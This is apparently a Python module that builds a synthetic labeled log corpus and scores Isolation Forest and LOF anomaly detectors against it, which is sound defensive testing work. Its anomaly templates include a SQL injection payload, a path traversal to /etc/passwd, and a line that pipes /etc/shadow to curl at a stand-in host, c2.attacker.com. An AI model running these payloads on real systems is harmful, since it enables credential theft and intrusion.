import time
import random
import uuid
from datetime import datetime, timedelta
from typing import List, Dict, Any, Tuple
import numpy as np
from sklearn.metrics import roc_auc_score, average_precision_score, precision_recall_fscore_support

from app.ml.features.vectorizer import LogFeatureExtractor
from app.ml.anomaly.isolation_forest import IsolationForestDetector
from app.ml.anomaly.local_outlier_factor import LOFDetector


class BenchmarkRecord:
    """Lightweight in-memory record mimicking LogRecord for benchmark evaluation."""
    def __init__(self, record_id: str, line_number: int, raw_text: str, message: str, level: str, service: str, timestamp: datetime, label: int, anomaly_type: str = "normal"):
        self.id = record_id
        self.line_number = line_number
        self.raw_text = raw_text
        self.cleaned_text = message
        self.message = message
        self.level = level
        self.service = service
        self.source = "benchmark"
        self.timestamp = timestamp
        self.cluster_id = None
        self.template = ""
        self.label = label  # 0 = normal, 1 = anomaly (ground truth)
        self.anomaly_type = anomaly_type


class SyntheticBenchmarkDatasetGenerator:
    """
    Generates realistic, labeled benchmark corpora with ground-truth labels (y_true)
    for rigorous model validation (Precision, Recall, F1, ROC-AUC, FPR).
    Ensures zero label leakage into unsupervised feature extraction and training.
    """

    NORMAL_TEMPLATES = [
        ("GET /api/v1/health HTTP/1.1 status=200 duration={duration}ms", "INFO", "web-gateway"),
        ("GET /api/v1/products/{id} HTTP/1.1 status=200 response_time={duration}ms", "INFO", "catalog-service"),
        ("POST /api/v1/auth/login HTTP/1.1 user=operator_{user_id} status=200", "INFO", "auth-service"),
        ("SELECT * FROM customer_orders WHERE customer_id={id} duration={duration}ms", "INFO", "db-pool"),
        ("UPDATE inventory SET stock=stock-1 WHERE item_id={id} status=OK", "INFO", "order-processor"),
        ("Worker node pool sync complete: {duration} tasks active, 0 failed", "INFO", "cluster-mgr"),
        ("Cache HIT for key session:{id} in {duration}us", "DEBUG", "redis-cache"),
        ("Heartbeat ping received from host worker-{id}.infra.internal", "DEBUG", "monitoring"),
        ("Token refresh requested for client_id=app-{id} grant_type=refresh_token", "INFO", "auth-service"),
        ("Processed message queue partition={id} offset=4819201 count=150", "INFO", "kafka-consumer")
    ]

    ANOMALOUS_TEMPLATES = [
        ("CRITICAL Authentication flood detected: 500 consecutive failed attempts for user=admin from IP=198.51.100.{id}", "CRITICAL", "auth-service", "brute_force_attack"),
        ("ALERT Potential SQL Injection attempt: ' OR '1'='1' UNION SELECT null, username, password_hash FROM user_credentials --", "CRITICAL", "web-gateway", "sql_injection"),
        ("FATAL java.lang.OutOfMemoryError: Java heap space at com.service.StreamBuffer.allocateMemory(StreamBuffer.java:412)", "FATAL", "order-processor", "memory_exhaustion"),
        ("ALERT Directory traversal attempt: GET /static/../../../../../../etc/passwd HTTP/1.1 rejected with 403 Forbidden", "WARN", "web-gateway", "path_traversal"),
        ("ERROR Kernel fault segmentation violation in libcrypto.so.1.1 at address 0x00007fff8e912c0", "CRITICAL", "cluster-mgr", "kernel_panic"),
        ("CRITICAL Zero-day deserialization exploit signature: com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl payload detected", "CRITICAL", "order-processor", "deserialization_attack"),
        ("ERROR Remote command execution attempt: ; cat /etc/shadow | curl -X POST https://c2.attacker.com/data", "CRITICAL", "web-gateway", "command_injection")
    ]

    @classmethod
    def generate_benchmark_corpus(
        cls,
        n_samples: int = 1000,
        anomaly_ratio: float = 0.05,
        seed: int = 42
    ) -> Tuple[List[BenchmarkRecord], np.ndarray, Dict[str, Any]]:
        rng = random.Random(seed)
        np_rng = np.random.RandomState(seed)

        n_anomalies = max(1, int(n_samples * anomaly_ratio))
        n_normals = n_samples - n_anomalies

        records: List[BenchmarkRecord] = []
        base_time = datetime(2026, 11, 23, 8, 0, 0)

        # 1. Generate normal operational records
        for i in range(n_normals):
            tmpl, level, svc = rng.choice(cls.NORMAL_TEMPLATES)
            duration = rng.randint(2, 45)
            obj_id = rng.randint(100, 9999)
            user_id = rng.randint(1, 500)
            msg = tmpl.format(duration=duration, id=obj_id, user_id=user_id)
            ts = base_time + timedelta(seconds=i * 2 + rng.randint(0, 1))
            raw = f"{ts.strftime('%Y-%m-%d %H:%M:%S')} [{svc}] {level} {msg}"

            records.append(BenchmarkRecord(
                record_id=str(uuid.uuid4()),
                line_number=i + 1,
                raw_text=raw,
                message=msg,
                level=level,
                service=svc,
                timestamp=ts,
                label=0,
                anomaly_type="normal"
            ))

        # 2. Generate injected ground-truth anomalies
        for j in range(n_anomalies):
            tmpl, level, svc, anom_type = rng.choice(cls.ANOMALOUS_TEMPLATES)
            obj_id = rng.randint(1, 254)
            msg = tmpl.format(id=obj_id)
            ts = base_time + timedelta(seconds=rng.randint(0, n_normals * 2))
            raw = f"{ts.strftime('%Y-%m-%d %H:%M:%S')} [{svc}] {level} {msg}"

            records.append(BenchmarkRecord(
                record_id=str(uuid.uuid4()),
                line_number=n_normals + j + 1,
                raw_text=raw,
                message=msg,
                level=level,
                service=svc,
                timestamp=ts,
                label=1,
                anomaly_type=anom_type
            ))

        # Shuffle to interleave anomalies realistically
        perm = np_rng.permutation(len(records))
        shuffled_records = [records[p] for p in perm]
        for idx, rec in enumerate(shuffled_records):
            rec.line_number = idx + 1

        y_true = np.array([r.label for r in shuffled_records], dtype=int)

        metadata = {
            "total_samples": len(shuffled_records),
            "normal_samples": n_normals,
            "anomaly_samples": n_anomalies,
            "ground_truth_anomaly_ratio": round(n_anomalies / len(shuffled_records), 4),
            "seed": seed
        }

        return shuffled_records, y_true, metadata


class SupervisedAnomalyEvaluator:
    """
    Computes standard evaluation metrics against known ground-truth labels:
    - Precision: TP / (TP + FP)
    - Recall / Sensitivity: TP / (TP + FN)
    - Specificity: TN / (TN + FP)
    - False Positive Rate (FPR): FP / (FP + TN)
    - F1-Score: Harmonic mean of precision and recall
    - ROC-AUC: Receiver Operating Characteristic Area Under Curve
    - PR-AUC: Average Precision (Area Under Precision-Recall Curve)
    """

    @staticmethod
    def evaluate(
        y_true: np.ndarray,
        y_scores: np.ndarray,
        y_pred: np.ndarray
    ) -> Dict[str, Any]:
        y_true = np.asarray(y_true, dtype=int)
        y_scores = np.asarray(y_scores, dtype=float)
        y_pred = np.asarray(y_pred, dtype=int)

        # Basic confusion counts
        tp = int(np.sum((y_true == 1) & (y_pred == 1)))
        fp = int(np.sum((y_true == 0) & (y_pred == 1)))
        tn = int(np.sum((y_true == 0) & (y_pred == 0)))
        fn = int(np.sum((y_true == 1) & (y_pred == 0)))

        # Rates and metrics
        precision = float(tp / (tp + fp)) if (tp + fp) > 0 else 0.0
        recall = float(tp / (tp + fn)) if (tp + fn) > 0 else 0.0
        specificity = float(tn / (tn + fp)) if (tn + fp) > 0 else 0.0
        fpr = float(fp / (fp + tn)) if (fp + tn) > 0 else 0.0
        f1 = float(2 * precision * recall / (precision + recall)) if (precision + recall) > 0 else 0.0

        # Continuous curve metrics
        try:
            roc_auc = float(roc_auc_score(y_true, y_scores))
        except Exception:
            roc_auc = 0.5

        try:
            pr_auc = float(average_precision_score(y_true, y_scores))
        except Exception:
            pr_auc = float(np.mean(y_true))

        return {
            "total_samples": int(len(y_true)),
            "ground_truth_anomalies": int(np.sum(y_true == 1)),
            "ground_truth_normal": int(np.sum(y_true == 0)),
            "predicted_anomalies": int(np.sum(y_pred == 1)),
            "confusion_matrix": {
                "true_positives": tp,
                "false_positives": fp,
                "true_negatives": tn,
                "false_negatives": fn
            },
            "precision": round(precision, 4),
            "recall": round(recall, 4),
            "specificity": round(specificity, 4),
            "false_positive_rate": round(fpr, 4),
            "f1_score": round(f1, 4),
            "roc_auc": round(roc_auc, 4),
            "pr_auc": round(pr_auc, 4)
        }


def run_supervised_anomaly_benchmark(
    algorithm: str = "isolation_forest",
    n_samples: int = 1000,
    anomaly_ratio: float = 0.05,
    feature_type: str = "tfidf",
    seed: int = 42
) -> Dict[str, Any]:
    """
    Executes a complete, leak-free supervised anomaly benchmark:
    1. Generates synthetic corpus with known labels (y_true).
    2. Vectorizes log text features WITHOUT label knowledge.
    3. Fits unsupervised anomaly model (Isolation Forest or LOF).
    4. Evaluates continuous scores and binary detections against ground truth.
    """
    start_time = time.perf_counter()

    # 1. Generate corpus
    records, y_true, meta = SyntheticBenchmarkDatasetGenerator.generate_benchmark_corpus(
        n_samples=n_samples,
        anomaly_ratio=anomaly_ratio,
        seed=seed
    )

    # 2. Extract features (unsupervised)
    texts = [r.cleaned_text for r in records]
    extractor = LogFeatureExtractor(
        feature_type=feature_type,
        max_features=500,
        ngram_range=(1, 2)
    )
    X = extractor.fit_transform(texts)

    # 3. Fit unsupervised anomaly model
    algo_lower = algorithm.lower().strip()
    if algo_lower in ["isolation_forest", "iforest"]:
        detector = IsolationForestDetector(contamination=anomaly_ratio, random_state=seed)
        res = detector.fit_predict(X, records)
    elif algo_lower in ["lof", "local_outlier_factor"]:
        detector = LOFDetector(n_neighbors=20, contamination=anomaly_ratio)
        res = detector.fit_predict(X, records)
    else:
        raise ValueError(f"Unsupported benchmark algorithm: {algorithm}")

    y_scores = np.array(res["anomaly_scores"], dtype=float)
    y_pred = np.array([1 if p else 0 for p in res["is_anomaly"]], dtype=int)

    # 4. Post-hoc ground truth evaluation
    eval_metrics = SupervisedAnomalyEvaluator.evaluate(y_true, y_scores, y_pred)
    total_time_ms = round((time.perf_counter() - start_time) * 1000.0, 2)

    return {
        "status": "SUCCESS",
        "benchmark_metadata": meta,
        "algorithm": algorithm.upper(),
        "feature_type": feature_type,
        "execution_time_ms": total_time_ms,
        "evaluation_metrics": eval_metrics,
        "summary": (
            f"{algorithm.upper()} achieved Precision={eval_metrics['precision']:.2f}, "
            f"Recall={eval_metrics['recall']:.2f}, F1={eval_metrics['f1_score']:.2f}, "
            f"ROC-AUC={eval_metrics['roc_auc']:.2f}, PR-AUC={eval_metrics['pr_auc']:.2f} "
            f"with FPR={eval_metrics['false_positive_rate']:.2%}"
        )
    }
